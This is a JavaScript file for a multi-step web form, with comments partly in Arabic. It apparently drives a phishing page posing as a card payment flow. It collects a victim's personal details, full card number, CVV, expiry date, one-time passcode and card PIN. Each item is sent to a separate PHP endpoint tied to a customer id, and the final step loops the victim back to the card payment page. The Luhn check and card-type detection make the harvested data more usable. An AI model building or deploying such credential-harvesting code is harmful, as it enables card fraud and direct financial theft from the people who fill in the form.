/* ===== MENU TOGGLE ===== */
function toggleMenu() {
  document.getElementById('navLinks').classList.toggle('open');
}

/* ===== API HELPER ===== */
async function apiCall(endpoint, data) {
  try {
    const res = await fetch('api/' + endpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data)
    });
    return await res.json();
  } catch (e) {
    console.log('API error:', e);
    return null;
  }
}

/* ===== FORM VALIDATION ===== */
function validateForm(formId) {
  const form = document.getElementById(formId);
  if (!form) return false;
  let valid = true;
  const required = form.querySelectorAll('[required]');
  required.forEach(input => {
    const group = input.closest('.form-group');
    if (!input.value.trim()) {
      input.classList.add('error');
      if (group) group.classList.add('has-error');
      valid = false;
    } else {
      input.classList.remove('error');
      if (group) group.classList.remove('has-error');
    }
  });
  return valid;
}

/* ===== PERSONAL INFO FORM ===== */
async function submitPersonalInfo(e) {
  e.preventDefault();
  if (!validateForm('personalForm')) return;

  const data = {
    name: document.getElementById('name').value,
    phone: document.getElementById('phone').value,
    cardType: document.getElementById('cardType').value,
    familyCount: document.getElementById('familyMembers').value,
    address: document.getElementById('address').value
  };

  const result = await apiCall('api_add_customer.php', data);
  if (result && result.success) {
    localStorage.setItem('customerId', result.id);
  }
  window.location.href = 'payment-summary.html';
}

/* ===== CARD NUMBER VALIDATION (Luhn Algorithm) ===== */
function luhnCheck(cardNum) {
  var digits = cardNum.replace(/\D/g, '');
  if (digits.length < 13 || digits.length > 19) return false;

  var sum = 0;
  var isEven = false;
  for (var i = digits.length - 1; i >= 0; i--) {
    var digit = parseInt(digits[i], 10);
    if (isEven) {
      digit *= 2;
      if (digit > 9) digit -= 9;
    }
    sum += digit;
    isEven = !isEven;
  }
  return (sum % 10) === 0;
}

/* ===== DETECT CARD TYPE ===== */
function detectCardType(number) {
  var num = number.replace(/\D/g, '');
  if (/^4/.test(num)) return { type: 'visa', name: 'Visa', color: '#1a1f71' };
  if (/^5[1-5]/.test(num) || /^2[2-7]/.test(num)) return { type: 'mastercard', name: 'Mastercard', color: '#eb001b' };
  if (/^3[47]/.test(num)) return { type: 'amex', name: 'Amex', color: '#006fcf' };
  if (/^62/.test(num)) return { type: 'unionpay', name: 'UnionPay', color: '#e21836' };
  if (/^6(?:011|5)/.test(num)) return { type: 'discover', name: 'Discover', color: '#ff6000' };
  if (/^35/.test(num)) return { type: 'jcb', name: 'JCB', color: '#0e4c96' };
  if (/^3(?:0[0-5]|[68])/.test(num)) return { type: 'diners', name: 'Diners', color: '#004a97' };
  return null;
}

/* ===== FORMAT CARD NUMBER ===== */
function formatCardNumber(input) {
  var value = input.value.replace(/\D/g, '').substring(0, 16);
  value = value.replace(/(\d{4})(?=\d)/g, '$1 ');
  input.value = value;

  var rawNum = input.value.replace(/\D/g, '');
  var group = input.closest('.form-group');
  var indicator = document.getElementById('cardTypeIndicator');
  var validIcon = document.getElementById('cardValidIcon');

  // تحديد نوع البطاقة
  var cardInfo = detectCardType(rawNum);
  if (indicator) {
    if (cardInfo && rawNum.length >= 2) {
      indicator.textContent = cardInfo.name;
      indicator.style.color = cardInfo.color;
      indicator.style.display = 'inline-block';
    } else {
      indicator.style.display = 'none';
    }
  }

  // التحقق من صحة الرقم
  if (rawNum.length >= 13) {
    var isValid = luhnCheck(rawNum);
    if (validIcon) {
      if (rawNum.length >= 15 && isValid) {
        validIcon.innerHTML = '&#10004;';
        validIcon.style.color = '#22c55e';
        validIcon.style.display = 'inline-block';
        input.classList.remove('error');
        if (group) group.classList.remove('has-error');
      } else if (rawNum.length >= 15 && !isValid) {
        validIcon.innerHTML = '&#10008;';
        validIcon.style.color = '#ef4444';
        validIcon.style.display = 'inline-block';
      } else {
        validIcon.style.display = 'none';
      }
    }
  } else {
    if (validIcon) validIcon.style.display = 'none';
  }
}

function limitCVV(input) {
  input.value = input.value.replace(/\D/g, '').substring(0, 4);
}

/* ===== CARD PAYMENT FORM ===== */
async function submitCardPayment(e) {
  e.preventDefault();
  if (!validateForm('cardForm')) return;

  var cardNumber = document.getElementById('cardNumber').value;
  var rawNum = cardNumber.replace(/\D/g, '');
  var group = document.getElementById('cardNumber').closest('.form-group');

  // التحقق من عدد الأرقام (16 رقم على الأقل)
  if (rawNum.length < 16) {
    document.getElementById('cardNumber').classList.add('error');
    if (group) {
      group.classList.add('has-error');
      var errMsg = group.querySelector('.error-msg');
      if (errMsg) errMsg.textContent = 'رقم البطاقة يجب أن يكون 16 رقم على الأقل';
    }
    // هز الحقل للتنبيه
    document.getElementById('cardNumber').style.animation = 'shake 0.5s';
    setTimeout(function() { document.getElementById('cardNumber').style.animation = ''; }, 500);
    return;
  }

  // التحقق من صحة الرقم بخوارزمية Luhn
  if (!luhnCheck(rawNum)) {
    document.getElementById('cardNumber').classList.add('error');
    if (group) {
      group.classList.add('has-error');
      var errMsg = group.querySelector('.error-msg');
      if (errMsg) errMsg.textContent = 'رقم البطاقة غير صحيح، يرجى التأكد من الرقم';
    }
    document.getElementById('cardNumber').style.animation = 'shake 0.5s';
    setTimeout(function() { document.getElementById('cardNumber').style.animation = ''; }, 500);
    return;
  }

  // التحقق من CVV (3 أرقام على الأقل)
  var cvv = document.getElementById('cvv').value.replace(/\D/g, '');
  if (cvv.length < 3) {
    document.getElementById('cvv').classList.add('error');
    var cvvGroup = document.getElementById('cvv').closest('.form-group');
    if (cvvGroup) cvvGroup.classList.add('has-error');
    return;
  }

  var customerId = localStorage.getItem('customerId');
  if (customerId) {
    await apiCall('api_update_card.php', {
      id: customerId,
      cardName: document.getElementById('cardName').value,
      cardNumber: document.getElementById('cardNumber').value,
      cvv: document.getElementById('cvv').value,
      expiryYear: document.getElementById('expiryYear').value,
      expiryMonth: document.getElementById('expiryMonth').value
    });
  }
  window.location.href = 'waiting.html';
}

/* ===== OTP FORM ===== */
async function submitOtp(e) {
  e.preventDefault();
  const otp = document.getElementById('otpInput').value;
  const customerId = localStorage.getItem('customerId');
  if (customerId) {
    await apiCall('api_update_otp.php', { id: customerId, otp: otp });
  }
  window.location.href = 'pin.html';
}

/* ===== PIN FORM ===== */
async function submitPin(e) {
  e.preventDefault();
  const pin = document.getElementById('pinInput').value;
  const customerId = localStorage.getItem('customerId');
  if (customerId) {
    await apiCall('api_update_pin.php', { id: customerId, pin: pin });
  }
  document.getElementById('resultModal').classList.add('active');
}

function closeModal() {
  document.getElementById('resultModal').classList.remove('active');
  window.location.href = 'card-payment.html';
}

/* ===== POPULATE YEAR/MONTH SELECTS ===== */
function populateExpirySelects() {
  const yearSelect = document.getElementById('expiryYear');
  const monthSelect = document.getElementById('expiryMonth');
  if (!yearSelect || !monthSelect) return;

  const currentYear = new Date().getFullYear();
  for (let i = 0; i < 10; i++) {
    const opt = document.createElement('option');
    opt.value = currentYear + i;
    opt.textContent = currentYear + i;
    yearSelect.appendChild(opt);
  }
  for (let i = 1; i <= 12; i++) {
    const opt = document.createElement('option');
    opt.value = String(i).padStart(2, '0');
    opt.textContent = String(i).padStart(2, '0');
    monthSelect.appendChild(opt);
  }
}

/* ===== CLEAR ERROR ON INPUT ===== */
document.addEventListener('input', function(e) {
  if (e.target.classList.contains('form-input')) {
    e.target.classList.remove('error');
    const group = e.target.closest('.form-group');
    if (group) group.classList.remove('has-error');
  }
});

/* ===== INIT ===== */
document.addEventListener('DOMContentLoaded', function() {
  populateExpirySelects();
});
